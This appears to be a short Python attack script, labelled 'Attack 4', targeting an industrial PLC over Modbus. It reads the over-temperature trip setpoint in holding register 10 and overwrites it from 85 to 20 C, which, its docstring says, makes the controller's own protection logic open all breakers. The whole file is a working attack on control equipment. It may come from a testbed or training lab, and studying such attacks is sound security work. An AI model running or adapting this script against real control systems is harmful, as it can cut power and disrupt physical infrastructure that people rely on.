"""Attack 4: change the over-temperature trip setpoint (register 10) from 85 to 20 C.
The PLC's own protection logic then sees 'temperature >= setpoint' and opens ALL breakers."""
from common import connect

c = connect()
print("before:", c.read_holding_registers(10, count=1, slave=1).registers[0], "C")
print(c.write_register(10, 20, slave=1))
